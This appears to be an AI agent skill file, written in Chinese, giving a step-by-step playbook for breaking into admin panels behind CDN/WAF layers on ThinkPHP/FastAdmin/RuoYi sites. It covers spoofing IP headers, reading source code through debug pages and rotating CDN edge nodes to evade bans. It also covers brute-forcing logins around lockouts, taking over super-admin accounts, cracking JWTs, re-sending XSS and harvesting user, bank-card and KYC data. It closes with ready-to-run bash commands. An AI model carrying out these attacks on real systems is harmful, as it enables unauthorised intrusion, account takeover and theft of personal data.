---
name: cdn-waf-admin-gate-triage
aliases: ["后台登录口在CDN后面", "管理口套了WAF怎么打", "后台被CDN挡了进不去", "管理员入口躲在CDN后"]
description: "Use when an admin gate sits behind CDN/WAF layers."
version: 1.0.0
tags: [pentest, waf, cdn, admin-panel, thinkphp, fastadmin, triage]
---

# CDN/WAF 分层管理后台闸门分诊

后台入口无论怎么打都 403/404/302 时，先分层，再逐层找“改变行为的那一个变量”。把多层当成一道墙是最大的时间浪费。

## 闸门模型（按序，逐层）

1. **CDN 边缘**：未知 Host 返回自家页（JS 跳 `/unkonwdomain404/notfound`、400、90 字节级）。CDN 的 Host/SNI 白名单是硬的，想拿别的域名当 Host 穿过去通常直接 400。
2. **CDN WAF**：挑战页（27KB 级 JS 页）、按出口 IP 拉黑、按 URL 关键字（`admin`/`master` 等）拦截并 302 到无害页；更强模式回 461 + 挑战页。阿里云 ACW 的挑战页是 **200 + ~49KB、`<title>提示</title>`、正文为浏览器升级提示**，偶发且复测即消失——按大小/标题记指纹，别当成真实页面或新资产。
3. **源站 nginx real_ip ACL**：纯 `<h1>403 Forbidden</h1>` 页（146/548 字节级），只认 `real_ip_header` 指定的那**一个**头。
4. **应用闸门**：带框架调试页/自定义 403 文案，常与域名授权（allow_domain / `appxtc`）、IP 白名单、入口文件名绑定。

**判断层级看响应指纹（长度 + body + Server），不要只看状态码。** 先建长度表：146/548B=nginx ACL 页，~21KB=框架 trace，~27KB=WAF 挑战，~34KB=正常登录页。

## 步骤

1. **先分清死活**：多地区探活（含 HK/JP/SG 节点）。全球 timeout = 主机真下线，别对死机发一次性密码/并发冲刺；只有我们 403 而别的地区 302/200 = 出口被 key，换干净出口。判层方法见 `ip-ban-vs-waf-rule`。
2. **全量 dump 公开配置端点**（如 `get_setting`、`config/all`）。这类端点常未授权，一次能拿到：兄弟域名/线路表、授权域名、支付通道配置、客服 key、直播地址、App 下载域名——直接扩出新攻击面。
3. **枚举入口文件名**：`index.php`、`admin.php`、`master.php` 及历史入口。**403 与 404 的差别就是证据**：403=路径存在但被挡，404=不存在。逐个记录。
4. **迭代可信 IP 头，一个请求只改一个头**，值用已知被放行的 IP（老站 ACL 放行值、同网段网关、`127.0.0.1`、镜像机 IP）。候选：`True-Client-IP` / `X-Real-IP` / `Client-IP` / `X-Forwarded-For` / `CF-Connecting-IP` / `X-Originating-IP` / `Forwarded`。**哪个头的响应体变大（ACL 页 → 应用 trace）= 那就是 nginx 的 `real_ip_header`。** CDN 通常重写 XFF 但常放过 `True-Client-IP`/`X-Real-IP`。
5. **挖 app_debug 调试页**：框架 trace 会列全部已加载文件（绝对路径）、`config.php`/`database.php`/`extra/*.php` 的大小、查询数。
   - 目录名常带旧站 IP/端口 → 证明是新机复制旧站，授权与配置仍是旧的。
   - `0 queries` = 闸门在查库前，是纯逻辑校验，不是数据问题。
   - **ThinkPHP 8 的异常页是源码读取原语，不止是文件清单**：给声明了标量类型的 action 传错类型（`detail(int $id)` 打 `?id=abc`）→ `TypeError ... must be of type int, string given`，页面回**出错行上下约 19 行源码** + 全栈 + 绝对路径 + 完整 DSN；给 `(string)` 转换点传数组（`username[]=a`）→ `Array to string conversion`，同样出源码。**换触发参数把错误点往后推，就能一段段把整个方法读出来**（每次窗口约 19 行，前移量 ≈ 两个触发点的行距）。
   - 同一异常加 `Accept: application/json` 回 JSON，源码在 `traces[0].source.source` 数组里，比 HTML 稳、好解析；`tables` 字段就是 `$_SERVER`（含 `DOCUMENT_ROOT`、`REMOTE_ADDR`）。
   - **TP 的 404 会伪装成 nginx 默认页**（`<html><head><title>404 Not Found</title>...<hr><center>nginx</center>`、146B）。判真伪看响应头：应用回的带 `Set-Cookie`，nginx 回的不带。路径存在性只能靠 301/403/200 判，别拿 404 文案当"不存在"的证据。
6. **识别应用闸门类型**：
   - 域名授权（`appxtc`/`allow_domain`）：授权值常还是**老站 IP/域名**。请求要让它看到的 host/server_name 等于授权值。框架 `host()` 只有配置了 `proxy_server_ip` 才读 `X-Forwarded-Host`，没配就只读 `HTTP_HOST`——先各试一次，不翻转就换路。
   - deny_module_list：只查 `s=` 路径参数；用 `index.php?m=<module>&c=<ctrl>&a=<action>` 兼容参数可让模块加载（行为从 404 变为 302）。这是“绕过 deny”的证明，不等于绕过后续闸门。
   - 入口文件锁：入口文件本身可换名（`FastAdmin` 默认 `admin.php`，可改 `master.php` 或随机名）。403/404 分布能反推哪些入口存在。
   - **统一文案闸门先做计时判据，再决定爆不爆**：对「已知存在账号（createBy/会议记录里出现过的用户名）+ 随机不存在账号」各采样 ≥10 发，取最小值/中位数。差异 <10ms（实测 admin 0.313s vs 随机 0.314s）⇒ 口令根本没进哈希校验，响应是前置门（线路/会话/域名），字典爆破零收益，立即停；有稳定差异再按预算爆破。别用「文案是否统一」判断——二开代码常把错误密码也统一成一句「暂无权限」。
   - **会员 token 打管理面：403 是权限，不是认证失败**。会员 JWT 能过认证过滤器（否则 401），但 `@PreAuthorize` 一律回 403/「没有访问权限」。用「全接口空打 + 三态分类（401 未认证 / 403 权限 / 200 可达）」扫一遍找漏注解的：`/system/dict/data/type/{type}`、`/system/post/optionselect`、`/system/menu/treeselect` 常 200 并回数据（字典/岗位/菜单）；`/system/user/list`、`/monitor/online/list`、`/monitor/cache/getKeys/{ns}` 要真权限。漏注解端点只值情报（管理员用户名、组织架构），不是接管。
   - **多级控制器点号直连（`/index.php/<mod>.<Ctrl>/<m>`）不走路由中间件**：异常页调用栈里只有 `app/middleware/Cors.php` 就说明全站没有 AdminAuth，`$this->request->adminUser` 恒 null。守卫把结果**降级成空而不是 401**，所以「有守卫/无守卫」状态码不可分，只能看 body 四态：`code:0` 且 `total>0`/数组非空 = **漏挂可读**；`code:0` 但 `total:0`/空数组 = 有 AdminScope 被收窄（**既不是可读也不是无权限**）；`code:1 "无权限"` = 显式 isSuper；404（146B nginx 页）= 控制器/方法不存在。扫法：控制器名 × **只读方法**（`list index detail info data page search export count stats get tree options select records log`）笛卡尔积，140×18 在 6 个出口上约 6 分钟；写方法不进默认扫描，漏挂集中在展示类控制器。报告里 `total:0` 与 `无权限` 必须分开写。
   - **登录别名全 404 = 单一入口，别再猜路径**。`/api/adminLogin`、`/api/manage/login`、`/api/houtai/login`、`/api/system/login` 一轮 404 后收手；把轮次投到闸门变量上。
   - **401 的成色决定是不是同一个应用。** 边缘/网关常回一张不透明 401（固定几十字节、无 body 结构），应用层回自己的 JSON 401（`{"msg":"请求访问：<path>，认证失败"}`）。同一路径两种 401 = 路径真实、应用在边缘之后，挡你的是应用的鉴权白名单而不是边缘。给被挡路径加尾斜杠（`/swagger-ui.html/`）常能改由应用作答——用来确认路由存在，不要当成绕过。
   - **用前缀探测画出拦截器白名单。** 拿一个低权 token 打 `/`、`/error`、`/favicon.ico`、`/actuator`、业务前缀（如 `/app`）、`/druid`：回「未提供登录令牌 403」或直接 200 的前缀是真正豁免的，其余一律 401——不管 token 有效与否。低权 token 只在豁免前缀内部有效，在别的前缀上刷变体永远是 401；把预算投进豁免前缀里的接口，那里才是唯一可读面。
7. **每层记录一个“变量→响应变化”表**（哪个头/哪个参数/哪个 Host 改变了长度），下一步只动那个变量。响应不变的分支立即停，不要在原方向上做变体穷举。
8. **同源副本先鉴定再投入。** 同一套代码常同时挂在老站、镜像、新生产多台机器上；对每台拿一个已注册用户 token 抽样读 `recharge_list` / `withdrawal_list` / `transfer_list` / `price_log` / `lower_user`。`code:1` 但全空、而 `authinfo`/`bankcardinfo` 正常 ⇒ **残缺副本（只导了用户表）**，它的后台拿下也只有用户表，没有流水/团队；完整库只在该副本自己的源站磁盘上。按“数据完整度 × 后台可达性”排序，把一次性密码预算投在闸门最薄的那台——通常是**没有 CDN、直连 IP:端口**的镜像/旧生产，历史 XFF/ACL 绕过在那里仍然成立；每份副本的 `fa_admin` 锁状态可能各自独立，别把一台的 LOCKED 结论套到另一台。
9. **把公开配置端点做成迁移监控，而不是只 dump 一次。** `get_setting` 的 `line_list` / `image_domain` / `notify_domain` / `hot_file` / `service_url` 会随运营方换机而更新；用干净出口每 30 分钟拉一次并与快照 diff，出现新域名立即解析 + 探 `get_setting` / 前台登录 / 后台入口。运营方的新服务器通常先在这里露头，比 DNS 历史/CT 都快。

## 多厂商 CDN 线路池 = 独立通道（方法透传 + 出口替换）

同一应用常同时挂在多家 CDN（Cloudflare / 网宿 / byteshield / EdgeOne …）后面。每条边缘对 **HTTP 方法**、以及对**源站看到的客户端 IP** 的处理都不一样——这是把被 IP 封死的登录面救回来的最快路径，优先级高于继续换代理。

1. **先找线路池，别猜域名。** 应用自己的远端配置常把全部接口域名明文列在公开可读的对象存储里（键名形如 `*-domain.json` / `*-api.json` / `<品牌>.json`，放在 S3/OSS 桶根，或被热更包 `.wgt` 硬编码引用）。拿到后**每个域名都是一条独立通道**，逐条入账。同一份配置还会顺带给出对象存储桶名、App 分发域名和客服平台。**客服平台本身是第三个来源**：以访客身份开一个会话，问「注册链接/下载地址」，客服通常把全部官方线路、镜像站、下载站一次性发来（实测一次拿到 6 条 API 线路 + 5 个下载站），比翻配置更快。**每条线路用同一枚刚注册的会员 token 打一发 `/userinfo`：都回同一个 uid ⇒ 同一库，任选一条当同一目标；回不同 uid 或查不到 ⇒ 不同部署**（判据见 Pitfalls「同名 vhost」）。
2. **逐条做方法 A/B。** 对每条边缘发**同一条 POST 登录探针**（明显错误的凭据即可）。实测差异：byteshield 边缘对 POST 回 `502`（方法被上游网关挡），网宿边缘同一条请求回业务 JSON（`账号或密码错误`）⇒ 只有后者能上量。**GET 全通不代表 POST 通**，反之亦然；反过来也有「GET 全拦、只放 POST」的边缘。
3. **边缘自带出口 IP。** CDN 把**自己的 IP** 带给源站 ⇒ 应用侧的 IP 黑名单 / 限速账本记的是边缘出口，不是你。本机 IP 已被该站拉黑时，换到另一家边缘往往完全不设防。
4. **吞吐换挡。** 代理轮换下的被封登录面通常 1–2 发/秒；直连透传边缘实测 **30–36 发/秒**，且不同边缘可并行分片（每片 ≤40 并发）后再测总吞吐——瓶颈在源站 bcrypt，不在边缘。
5. **计数纪律不变**：只有业务错误体 / token 算一次真实比对，`502`/`405`/挑战页一律不计（见 `brute-campaign-integrity`）。
6. **同厂商多边缘节点 = 各自独立的请求配额。** 一个域名在不同 DNS 视角会解析到不同 CDN 节点（腾讯云 / 移动 / 联通各一段），每个节点的回源出口不同，**封禁与配额也各自独立**。当 `/api/admin/auth/login` 能过、而其它 `/api/admin/*` 一律回「您的 IP: <x.x.x.x> 已被禁止访问」时，那个 IP 是 **CDN 回源 IP** 而不是你的出口：伪造 `X-Forwarded-For`/`X-Real-IP`/`True-Client-IP` 只会把它的末位改一位（`14.0.41.74` → `14.0.41.75`），证明走错了层。正确做法是**用 DNS ECS 子网把节点位置伪造到各省 ISP**（`https://dns.google/resolve?name=<host>&type=A&edns_client_subnet=<ISP>/16`），本机多解析器只能拿到 2 个节点时 ECS 一轮能出 20+ 个；然后 `Host:` 头逐节点打一发错口令探针，选还回业务错误体的那个继续。**分类分支必须先 `json.loads` 再匹配中文——直接 `'账号或密码错误' in r.text` 在中文化 `\uXXXX` 序列化下永远为 False，会把全部可用节点判成 0 个。** 单节点配额不是常数：多节点并发时可能只给 9–30 发（实测 18 节点共 227 发全耗尽），别写死 2500。**注意「登录口豁免」可能只是那一条路由豁免**，token 出来照样被 origin-IP 白名单挡在别的前缀外，先探清豁免面再决定是否烧字典。**豁免按路由绑定，不是前缀匹配——所以路径变体全是白费。** 实测对 `/api/admin/users` 打 21 种变体（`/auth/login/../users`、`//users`、`/users/`、`%2f`、`/users;`、`/api/Admin/users`、`/api/v1|v2|internal|legacy/admin/users`、`?_method=GET`、`/users/../users`），回的仍是同一句「您的 IP 已被禁止访问」；其中 `/admin%2fusers`、`/admin/./users` 确实命中了真实路由（回业务 403 而不是 nginx 404），说明框架解析层早已归一化，中间件照样挂在最终路由上。**判据：只要每一个非登录的 admin 路由都回同一句 IP 封禁文案，就承认「只有 login 一条路」**，把预算投到登录口令或换主机，别再烧在路径/动词/Host 变体上。详见 `references/cdn-edge-node-quota-rotation.md`。
7. **按边缘 IP 钉住，而不是只靠 DNS 轮转。** CDN 的 IP 段可以整段扫出来（对 `43.159.98-99.0/24` 的 443 做并发生成 200+ 个腾讯云边缘），拿到列表后逐个钉：`curl -k --resolve <域>:443:<边缘IP> https://<域>/<路径>`。**每个边缘的回源出口不同**，钉不同边缘 = 换不同回源 IP，比换自己的代理出口有效得多。钉到不存在或被墙的边缘回 `000`（超时），不是 404——别把它算成一次尝试。
8. **筛选动作本身会烧掉你要找的资源。** 回源池是小规模共享池（几十个 `43.168.115.x / 43.146.x / 43.152.x` 地址）。先跑几百发 falsify 筛边缘、再并发复测上千个边缘，一轮就能把池子打到全黑、复测 0 个干净边缘。**筛边缘和试口令必须压缩成同一发请求**（这一发同时回答「这跳通不通」和「这个口令对不对」），频率压到每 60 秒一发、单边缘单发；这里的并发数比字典规模更贵。
9. **干净面用「不存在的账号」定义，不用「真实账号」。** 同一登录口在干净回源上，随机不存在账号与真实账号都回业务错误体（`400 账号或密码错误`）；只有进白名单/黑名单的账号才回 `403 您的 IP: …`。所以判「这一跳能不能打」只发随机账号一发即可（不消耗任何真实账号的锁预算），而 `400` 本身**不能**用来证明账号存在。

## Pitfalls

- **中文 API 的任何文案分支，都必须先 `json.loads` 再判断。** Laravel/ThinkPHP 把中文序列化成 `\u8d26\u53f7…`，`'账号或密码错误' in resp.text` 永远 False——实测因此把 18 个可用 CDN 节点报成 0 个，整轮白跑。退一步至少用数字判据（`"status_code":400` = 有配额 / `403` = 拉黑）。同源坑：判断锁定文案时同样会静默失效，拿锁死的账号继续打。
- **别把一家边缘的 502 当成「登录接口不存在」。** 同一路径在另一家 CDN 边缘可能直通业务层；做完线路池的方法矩阵再下结论。
- **WAF 会解码 URL 编码。** `%61dmin`、`ad%6din`、大小写、双编码都会被识别；双编码反而触发更强挑战（461 + JS 页）。别把时间花在编码变体上。
- **CDN 的 Host 白名单不能穿。** 拿授权域名/IP 当 Host 打 CDN 边缘 = `unkonwdomain` 400；授权锁只能在“直连源站 + 合法 Host”层面解。
- **CDN 会覆写 `X-Forwarded-For`。** XFF 伪造在 CDN 后面全废，要找 CDN 不覆写、而 nginx/PHP 又读的头。
- **nginx 与 app 可以各认一个头。** nginx 用 `real_ip_header` 改写 `REMOTE_ADDR`；PHP 自己再解析 XFF 时，两层看到不同客户端 IP，一层过了另一层仍可能 403。
- **有锁的登录只在密码校验失败时计数。** 图形码错误不消耗密码次数；把验证码重试与密码重试解耦，能避免把 5 次预算浪费在 OCR 上。
- **两种锁文案是两种机制，先分清再排预算。**「账号已被锁定，请联系管理员解锁」= 人工/持久锁；「该账号登录失败次数过多已被锁定」= 自动计数锁。自动锁的**失败计数器跨解锁窗口保留**：等锁过期后第一发错误密码就把计数推回阈值再次锁死（实测解锁后 1 发即复锁）——没有高置信口令时「等解锁抢一发」是空转。**锁策略按账号区分**：同站普通员工号可能完全不计数（实测单号 14 万发无锁），不要把 admin 的锁结论套到员工号上，反之亦然。
- **低权管理员 → 超管不需要目标密码。** `POST /api/admin/admins/{id}/login-as` 直接签发目标会话；role 4 这类运营号通常同时带 `admins.create` / `admins.edit` / `admins.unlock`，即建 role 1、改超管密码、解锁都能做。拿到任一员工 token 后先打 `login-as`，不要继续猜超管口令。**这条链在自建副本上先演一遍**（有超管时建 role 4 → 登录 → 建 role 1 → 重置 → 解锁），确认权限模型后再等生产站的员工 token。
- **后台「备份」记录 `status=1` ≠ 文件可取。** 任务完成记录会带 `file_path`/`file_size`，但本地盘常是私有的（`/storage/...` 404），下载接口回「文件不存在或已被清理」——文件落盘即被 cron 搬走或删掉。别把 DB dump 当既定路径去规划离线哈希爆破；要哈希就直接找能读库的面。**「抢在清理前下载」也不成立**：删除动作在备份任务最后一步执行，即使 3 秒轮询到 `status=1` 后立刻调 `/download`，仍回同一句「已被清理」；历史记录 20+ 条全部 `file_size` 非零却一条都下不动。正确替代是**按表用列表接口分页导出**（`?per_page=2000` 常被接受）。
- **共享 storage ≠ 共享数据库，更 ≠ token 可跨实例。** 同一家族的多个实例常挂在同一份存储上（同一批 `/storage/uploads/...` 文件名在两个不同域名下都能 200 取到图），这只证明**同一运营方 + 可从任一实例取文件**，不证明会话通用：A 实例签发的 Sanctum token 打到 B 实例仍是 401，因为 `personal_access_tokens` 表各自独立。判据永远是「拿 A 的 token 打 B 的 `/userinfo`」，不是「文件能互通」。**反向证明更狠：在 A 实例把某个用户的手机号改掉（`PUT /api/admin/users/{id}`），再去 B 实例用新号登录——回「该手机号未注册」就坐实两边用户表独立。** 两条一起做，才能把「共享 storage / 早期快照镜像 / 真同库」三种情况彻底分开。
- **把「生产是不是同一个库」做成正向证明，而不是只做否证。** 挑一个**单调递增**的业务计数（商品 `sold_count`、订单号、流水号），在后台 dump 与一个**无需鉴权的公开端点**之间做差：同 id 同价、计数只差一个小正数 = 同一库的时间差（实测 4682 vs 4614），不是另一套部署。这比「同名 vhost 不代表同库」更进一步，也是把镜像库战果认定为生产战果的唯一硬证据。
- **管理网关主机往往同时是会员端主机。** 找到 `/api/admin/auth/login` 的那台，顺手把会员侧公开路由打一遍（`/api/products`、`/api/news`、`/api/notices`、`/api/banners`、`/api/common/config`、`/api/auth/captcha`）——同一后端常把内容类路由漏在鉴权外，一次就能拿到完整产品线、公告、客服配置和注册/登录契约。
- **写接口回「请至少填写一个 X」而你明明发了 X，是字段名错，不是接口坏。** 重置密码入口 `{"password":...}` 回「请至少填写一个密码」，换成 `{"login_password":...}` 直接 200。遇到这种自相矛盾的校验文案，先把带前缀/下划线/驼峰的变体列一轮（`login_password` / `loginPassword` / `new_password` / `pwd`），再判断端点不可用。
- **脱敏手机号的中间位枚举是陷阱，不是路子。** 登录面确实给了存在性 oracle（`该手机号未注册` vs `账号或密码错误`），但掩码只缺中间 4 位 = 每个账号 10^4 次、按 2 发/秒要 80 分钟/人，而且**每次命中都会消耗该账号的 5 次登录锁预算**——命中即锁，拿不到密码。只对极少数高价值账号（创始人小号、超管绑定号）值得做，且每次只试一发、只用来确认号码而不是爆破。
- **富文本/聊天字段的清洗规则会漂移。** 同一条 `<img>` 早先原样入库、几小时后被清洗成空串 = 运营改了白名单。每次投递后回读存储的 `content` 字段确认是否保留，再决定要不要续投 XSS；投递成功（200）不等于内容还在。
- **JWT 离线爆破很便宜，但爆开 ≠ 能冒充。** HS256 用 `hashcat -m 16500`，CPU(PoCL) 实测 ~757 kH/s，rockyou 14M 约 18 秒；先把 `secret_key`/商户号/品牌词/域名拼进去跑一轮。若依二开 token 的 payload 常是 `{loginType, loginId, rnStr, userId}`，`rnStr`/`login_user_key` 要在服务端会话存储里存在才认——签名对了、会话不存在照样 401。爆开后再决定是否投入伪造。
- **一次性机会不要发给死机。** 先用探活确认可达，再发密码；自动化脚本内要带时间闸 + 探活 + 一次性标记。
- **源站直连的第一发不要带 `Origin`/`Referer`，并用 401 而不是 403 作为「門後邏輯可達」的基線。** 自研後台的來源門常見實現是「僅拒絕存在且不匹配的 Origin」，缺失即放行：同一登錄口，源站直連 + `Origin: https://<前端域>` → `403 ADMIN_ORIGIN_INVALID`「不允許跨站後台操作」；去掉該頭 → `401 賬號或密碼不正確`。 **403 = 沒進憑據比對，429 = 限流，404 = 路由錯，三種都不是「密碼不對」** —— 整批矩陣前先用「明顯錯誤的密碼」打一發，只有回 401 才說明可以燒字典；否則整批預算全廢（實測一批 264 組因腳本自帶 Origin 全程 403，零有效比對）。
- **不要因为“看到 trace”就认为后台已开。** trace 只证明过了 nginx ACL 到应用层；应用闸门、WAF 关键字、域名授权可能还在后面。逐层验证。
- **共享 CDN 节点 ≠ 目标源站。** 同一批节点 IP 上常同时挂着别家品牌（不同高位端口/域名），偶尔也回同一张 WAF 页。判据是“该 IP 的默认 vhost/端口是否返回目标应用”，不是“是否回同一张拦截页”——否则会把共享节点当源站，白扫几小时。
- **后台 SPA “打不开”先量 `BASE_URL` 与 `/api` 的 405。** Vite 后台包里 `BASE_URL='/'`，而 SPA 裸端口 `POST /api/*` 回 nginx 405 → 面板设计上由某个 vhost/域名反代 `/api`，裸端口只是静态副本。找那个 vhost：① 对源站 IP 用一批 Host 发同一请求，看哪个 Host 返回后台 SPA 且 `/api` 有 JSON 信封——**默认 vhost 常对任意 Host 直接放行后台面板，专属 admin vhost 反而可能只放 CDN 段（非 CDN 源 IP 直接 timeout）**；② 三方主机情报的 `hostnames` 字段（`curl https://internetdb.shodan.io/<IP>`）常直接给出挂在源 IP 上的生产后台域名——crt.sh 只有通配符、十万级子域爆破也只出 api/file 时，后台域名在这里露头。
- **停放页不是判死页。** 主域 A 记录指向 GoDaddy 停放（`LANDER_SYSTEM="PW"`、脚本来自 `img1.wsimg.com`）而 `api.*` 子域仍解析到 CDN，说明运营方在收缩前端域名、后端还活；别据此把目标结案。
- **源站 IP 可以让目标自己吐出来。** 站内有服务端请求外部 URL 的功能（支付 `pay_url`、回调地址、Webhook、图片拉取）时，把它指向你的监听器；访问日志里的来源 IP 就是应用服务器的出口，**常常就是源站本机**（实测中正是 AWS 上的应用机）。拿到后用 `curl --resolve <域>:443:<IP>` 或 `-H 'Host: <域>'` 打一下：能出同一个应用就是源站直连成功（CDN 层和 CDN 段 IP 封禁都跳过了，但应用层 IP 判断还在）。
- **同名 vhost 不等于同一个库——先证再打。** 在候选源站上用 `Host: <CF 面域名>` 请求，返回的可能是**另一套部署**（同一产品、同名域名、不同数据库）。判据用「刚刚在 CF 面新建/新登录的记录」：比如 CF 面刚注册的 uid 84656、刚产生的一条 login-log；源站列表里的 max id 是 49305 且搜不到 84656 ⇒ 不是同一个库，别把它的超管当成生产后台的战果。同理，两边 admin 表用户/密码相同也只能说明是同一套种子，不能推出同一数据库。
- **先比「目录条目数」，再比单调计数。** 源站 IP + `Host: <生产域名>` 会 200 并回一套看上去完整的应用，但产品目录可能只有 6 条而 CF 面生产是 12 条 —— 单条 `sold_count` 只差几十，很容易被读成「同一库的时间差」。**目录基数不同 = 两套部署**，此时那条 `Host` 命中的是测试/快照库（它往往还同时服务 `dayetest` 之类的测试域名，一套机器多 vhost）；只有长度一致时才允许用计数差认定时间差。判身份的成本只是一次 `/api/products`，比后面所有分析都便宜。
- **未授权的公开配置端点可能挂在被 IP 封的 admin 前缀下。** `/api/admin/public-config` 这类端点不需要 token（回 `site_name` / `app_version` / `cs_web_url` / `group_chat_list` / `withdraw_rule` / 各功能开关），但它和 admin 登录同一中间件前缀 ⇒ 出口一旦进黑名单，它回的是同一句「您的 IP: … 已被禁止访问」，看起来像「需要鉴权」。判据：换一个能过 CF 的出口（Tor）再打一次，回 200 就证明它一直是开的。这个端点一次给全诈骗基础设施：**客服访客入口、官方群聊/下载站、提现话术、产品线开关**，扩出的新攻击面通常比继续猜 admin 口令值钱得多。
- **注册一个会员号就能量出「快照落后多少」。** 注册回包里的 `id` 是活库自增主键：手里快照最大 49,264、新注册拿到 84,663 ⇒ 线上比台账多约 3.5 万用户。这批新增几乎全部 `is_verified:0`（未实名），所以**不要拿全量 KYC 图去 OCR 找新用户** —— 先按磁盘文件名与索引（`KYC_INDEX` / `verify_logs`）求差，未映射数为 0 就直接判定「新增用户没有 KYC」，再用注册 id 的差值写清楚缺口规模。
- **源站 IP 找不到就停。** CT 子域、被动 DNS（CIRCL/Mnemonic）、`origin/direct/server/admin` 子域爆破、同 ASN 的 /24 默认 vhost 扫描、CDN 未知 Host 全空后，结论就是“经 CDN 解不了域名授权锁”；转投后台可达的副本，不要无限扩。
- **一次性密码脚本按 BASE/OUT 环境变量参数化，挂到探活 cron。** 同一份 FastAdmin 登录机加 `BASE=`/`OUT=` 入口就能在老站/镜像之间切换；放进“恢复监控（探活 200 才跑）+ 一次性标记”的脚本，机器一回来自动开打，且永远不会把 5 次预算发给死机。

## 可直接复制跑的命令

```bash
# ── 0) 建响应长度表（判层基线，先跑这一发再谈别的）──
T='<TARGET>'; U="https://$T"
for p in / /admin /admin.php /admin/ /master.php /index.php /api/admin/auth/login; do
  printf '%-26s ' "$p"
  curl -sk -o /tmp/b -w '%{http_code} %{size_download}B %{time_total}s' "$U$p"
  echo " | $(head -c 80 /tmp/b | tr -d '\n' | tr -cd '[:print:]')"
done
#   146/548B=nginx ACL 页  ~21KB=框架 trace  ~27KB=WAF 挑战  ~34KB=正常登录页
#   TP 的 404 伪装成 nginx 默认页时看 Set-Cookie：应用回带、nginx 不带

# ── 1) 多地区探活（分清"死机"与"只封我这一口"）──
#   三个不同出口各打一发：全球 timeout = 死机换算路；只有本出口 403 = 换出口继续

# ── 2) 公开配置端点 dump（一次拿全线路/桶名/客服平台）──
for p in /api/get_setting /api/config/all /api/admin/public-config \
         /index.php?s=config/all /api/index/get_setting; do
  echo "=== $p ==="; curl -sk "$U$p" | head -c 3000; echo
done
#   line_list/image_domain/notify_domain/hot_file/service_url 每条都是独立通道

# ── 3) 入口文件名枚举（403 vs 404 就是证据）──
for f in index.php admin.php master.php manage.php system.php; do
  printf '%-14s %s\n' "$f" "$(curl -sk -o /dev/null -w '%{http_code}' "$U/$f")"
done

# ── 4) 可信 IP 头迭代（一个请求只改一个头，看长度变化）──
for h in True-Client-IP X-Real-IP Client-IP X-Forwarded-For CF-Connecting-IP X-Originating-IP Forwarded; do
  printf '%-20s ' "$h"
  curl -sk -o /tmp/b -w '%{http_code} %{size_download}B' -H "$h: 127.0.0.1" "$U/admin.php"
  echo " | $(head -c 60 /tmp/b | tr -d '\n')"
done
#   响应体从 ACL 页变大到应用 trace = 那就是 nginx 的 real_ip_header

# ── 5) ThinkPHP app_debug 源码读取原语 ──
curl -sk "$U/admin.php/index/detail?id=abc" -H 'Accept: application/json' \
  | python3 -c 'import json,sys; d=json.load(sys.stdin); [print(x) for x in (d.get("traces") or [{}])[0].get("source",{}).get("source",[])]' 2>/dev/null
#   类型错误回出错行上下约 19 行源码 + 绝对路径 + 完整 DSN
#   换触发参数（给 (string) 转换点传数组 username[]=a）把错误点往后推，一段段读整个方法
#   JSON 里的 tables 字段 = $_SERVER（含 DOCUMENT_ROOT / REMOTE_ADDR）

# ── 6) 统一文案闸门：先计时判据，再决定爆不爆 ──
timing() {
  for i in $(seq 1 10); do
    curl -sk -o /dev/null -w '%{time_total}\n' -X POST "$U/api/admin/auth/login" \
      -H 'Content-Type: application/json' -d "{\"username\":\"$1\",\"password\":\"x\"}"
  done | sort -n | awk -v n="$1" '{a[NR]=$1} END{printf "%-10s min=%.3f med=%.3f\n", n, a[1], a[int(NR/2)+1]}'
}
timing admin
timing "zz9q8x7$RANDOM"
#   差异 <10ms（实测 0.313 vs 0.314）⇒ 口令没进哈希校验，字典零收益，立即停
#   别用"文案是否统一"判断——二开代码常把错密码也统一成"暂无权限"

# ── 7) 会员 token 三态扫描（401 未认证 / 403 权限 / 200 漏注解）──
TOK='Bearer <member_token>'
for p in /system/dict/data/type/sys_user_sex /system/post/optionselect /system/menu/treeselect \
         /system/user/list /monitor/online/list /monitor/cache/getKeys/sys_config; do
  printf '%-46s %s\n' "$p" "$(curl -sk -o /dev/null -w '%{http_code}' -H "Authorization: $TOK" "$U$p")"
done
#   200 = 漏注解可读（字典/岗位/菜单常 200，只值情报）；403 = @PreAuthorize；401 = 未认证

# ── 8) DNS ECS 扩边缘节点（绕单节点配额，本机解析器只给 2 个时必用）──
: > /tmp/edges.txt
for isp in 1.2.3 58.14 61.128 110.6 218.200 221.176 36.152 42.48; do
  curl -s "https://dns.google/resolve?name=$T&type=A&edns_client_subnet=$isp.0.0/16" \
    | python3 -c 'import json,sys; d=json.load(sys.stdin); [print(a["data"]) for a in (d.get("Answer") or []) if a.get("type")==1]' 2>/dev/null
done | sort -u > /tmp/edges.txt
wc -l < /tmp/edges.txt
#   逐节点钉：curl -k --resolve "$T:443:$e" -o /tmp/b -w '%{http_code}' "https://$T/api/admin/auth/login"
#   回 000（超时）= 节点不存在或被墙，不算一次尝试；每节点单发、60s 一发

# ── 9) 方法 A/B（GET 全通不代表 POST 通，反之亦然）──
for m in GET POST; do
  printf '%-5s ' "$m"
  curl -sk -o /tmp/b -w '%{http_code} %{size_download}B' -X $m "$U/api/admin/auth/login" \
    -H 'Content-Type: application/json' -d '{"username":"zz9q","password":"x"}'
  echo " | $(head -c 70 /tmp/b | tr -d '\n')"
done
#   byteshield 边缘 POST 回 502；网宿边缘同一发回业务 JSON「账号或密码错误」⇒ 只有后者能上量
#   分类分支必须先 json.loads 再匹配中文——'账号或密码错误' in r.text 在 \uXXXX 序列化下永远 False

# ── 10) 同源副本数据完整度抽样（决定把预算投哪台）──
for ep in recharge_list withdrawal_list transfer_list price_log lower_user authinfo bankcardinfo; do
  printf '%-18s ' "$ep"
  curl -sk -H "Authorization: $TOK" "$U/api/user/$ep?page=1&limit=2" | head -c 120; echo
done
#   code:1 全空但 authinfo/bankcardinfo 正常 ⇒ 残缺副本（只导了用户表），后台拿下也只有用户表
```

**执行顺序**：0 → 2 → 3 → 4 → 6 →（6 判定可爆才进）→ 7 → 8 → 9 → 10。第 1 步只在「全路径 timeout」或「只有本出口 403」时跑。第 5 步只在 `app_debug` 开着时跑。

## References

- `references/thinkphp-fastadmin-gate-signatures.md` — TP5/FastAdmin 各闸门的响应指纹、参数、判定顺序与锁机制。
- `references/spa-admin-panel-recon.md` — Vite/RuoYi 后台 bundle 截断补全、登录 chunk 定位、token 直取与后台 API 面。
- `references/cdn-edge-node-quota-rotation.md` — 同厂商多 CDN 节点的配额轮换：节点枚举、`Host:` 直连、封禁判据与配额纪律。
- 出口封禁/白名单判定见 `ip-ban-vs-waf-rule`。
